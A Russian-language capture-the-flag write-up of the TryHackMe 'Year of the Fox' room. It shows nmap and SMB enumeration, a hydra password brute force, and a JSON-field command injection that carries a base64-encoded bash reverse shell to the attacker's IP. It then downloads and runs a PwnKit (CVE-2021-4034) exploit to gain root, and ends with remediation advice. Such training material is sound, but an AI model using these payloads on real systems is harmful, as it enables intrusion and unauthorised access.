# [TryHackMe](https://tryhackme.com): [Year of the Fox](https://tryhackme.com/room/yotf)

**Дата: 28.11.26**

### Сложность: Hard

**Мой IP: 192.168.130.244**

**IP Цели: 10.113.169.21**

### **Лаборатория: TryHackMe, все действия легитимны**

### Цель - получить три флага. Веб флаг, который встретится нам по пути, флаг пользователя и флаг root

**Инструменты: nmap, bash, netcat, enum4linux, hydra, burpsuite, python, wget, searchsploit** 

---

Давненько я не проходил машинки на TryHackMe, в жизни были дела. Но вот я здесь, и перед нами **Year of the Fox**. Моя первая Hard машинка на TryHackMe

Начнём со сканирования `nmap`, чтобы узнать какие порты открыты:

```bash
sudo nmap -T4 --min-rate 2000 10.113.169.21 -p-
```

![nmap 1 results](images/nmap-results-1.jpg)

И нам выдало 3 порта, но прежде чем приступать к действиям, давайте сделаем полный скан этих трёх портов:

```bash
sudo nmap -sC -sV 10.113.169.21 -p 80,139,445
```

![nmap 2 results](images/nmap-results-2.jpg)

Второе сканирование выдало нам более подробный результат, поэтому давайте для начала начнём с 80-ого порта, с сайта

![try to connect](images/try-to-connect.jpg)

Но для соединения нужен юзернейм и пароль, поэтому пока что взаимодействовать с сайтом мы не можем, но у нас также остались открытые `SMB` порты, и давайте использовать их.

Начнём сканирование с `enum4linux`:

```bash
enum4linux 10.113.169.21
```

![enum4linux results](images/enum4linux-results.jpg)

И мы получили огромный вывод, но главные строки я показал на скриншоте. Они означают, что в системе есть два пользователя, `fox` и `rascal`

Сначала я решил использовать `hydra` для пользователя `fox`, используя огромный словарь `rockyou.txt`, но это не дало результата. Поэтому я перешёл на второго пользователя, на `rascal`:

```bash
hydra -l rascal -P /usr/share/wordlists/rockyou.txt 10.113.169.21 -t 16 -I -V http-head /
```

![hydra results](images/hydra-results.jpg)

И вот мы нашли пароль от пользователя `rascal` -- **summer01**. Сам пароль у вас может быть другим т.к после перезапуска машинки пароль меняется. Теперь давайте зайдём на сайт

![http site](images/sam-site.jpg)

Внутри нас встречает `Rascal's Search System`, в котором видимо можно искать файлы. 

![search results](images/search-button-results.jpg)

Теперь давайте запустим `burpsuite`, и попытаемся найти там `OS Command Injection`:

```bash
burpsuite
```

---

Два часа я потратил на то, чтобы получить `reverse-shell`. Два часа, вот дерьмо. Но главное я нашёл его! Я закодил свою команду на base64, и прямо в теле `"target":""` я ввёл команду, которая задекодила мой base64 и исполнила его. Вот мой финальный результат, но сначала давайте откроем слушателя на другом терминале kali:

```bash
nc -lvnp 4444
```

И теперь подключаемся к нашему 4444-ому порту:

```bash
{"target":"\" \necho YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEzMC4yNDQvNDQ0NCAwPiYx | base64 -d | bash\n"}
```

В этой команде мы пишем закодированную в base64 строку *(Которая переводится как: `bash -i >& /dev/tcp/192.168.130.244/4444 0>&1`)* и после она выполняется в `bash` и отдаёт нам `reverse-shell`.

Теперь, с `reverse-shell` давайте в первую очередь получим нормальный терминал:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

И теперь, с нормальным терминалом давайте найдём первый веб флаг:

```bash
find / -name *web-flag* 2>/dev/null
```

Отлично, и теперь прочитаем его:

```bash
cat /var/www/web-flag.txt
```

Но теперь нам нужно повысить привилегии, давайте сначала будем искать нестандартные `SUID` биты:

```bash
find / -type f -perm -04000 -ls 2>/dev/null
```

![find results](images/find-results.jpg)

В первую очередь в глаза бросается `pkexec`, давайте посмотрим его версию:

```bash
/usr/bin/pkexec --version
```

И его версия - **0.105**. Это золото, на этой версии есть [CVE-2021-4034](https://ine.com/blog/exploiting-pwnkit-cve-2021-4034-techniques-and-defensive-measures). Давайте попробуем получить `root`:

Для начала скачиваем **CVE-2021-4034.py**. Теперь, давайте запустим на kali сервер, с которого скачаем его:

```bash
python3 -m http.server 8000
```

И теперь скачиваем его на цели, но сначала перемещаемся в папку `/tmp`:

```bash
cd /tmp
```

```bash
wget 192.168.130.244:8000/CVE-2021-4034.py
```

Теперь даём права на запуск:

```bash
chmod +x CVE-2021-4034.py
```

И запускаем:

```bash
/tmp/CVE-2021-4034.py
```

![whoami results](images/whoami-results.jpg)

И всё, теперь у нас есть `root`. Теперь читаем второй флаг:

```bash
cat /home/fox/user-flag.txt
```

И третий флаг в `root`:

```bash
cat /root/root.txt
```

И вот чудо, создатель машинки решил заставить нас побегать в поисках `root` флага. Но он находится в `/home/rascal` прямо в файле `.did-you-think-I-was-useless.root`. Давайте просто прочитаем его:

```bash
cat /home/rascal/.did-you-think-I-was-useless.root
```

И в итоге мы прошли машинку

## РЕКОМЕНДАЦИИ ПО УСТРАНЕНИЮ УЯЗВИМОСТЕЙ:
  1. **Закрыть 139 и 445 порты т.к они не используются и опасны**
  2. **Сделать фильтр на самом сайте лучше, чтобы было невозможно использовать OS Command Injection**
  3. **Обновить пакет polkit (в состав которого входит pkexec) до актуальной версии, а как временную меру забрать у него SUID бит**

А всем удачного дня/вечера


..мой личный комментарий к машинке:

- не знаю, как будто даже [The Server From Hell](https://github.com/amniz1ya1-droid/tryhackme-writeups/blob/main/medium-rooms/linux/the-server-from-hell/README.md) был сложнее, хотя он лишь medium. Я ожидал чего-то большего от *hard* машинок на TryHackMe. Стоит ли переписывать райтап и проходить машинку по оригинальному пути, а не с помощью CVE-2021-4034..? Хотя нет. В пентесте главное - эффективность
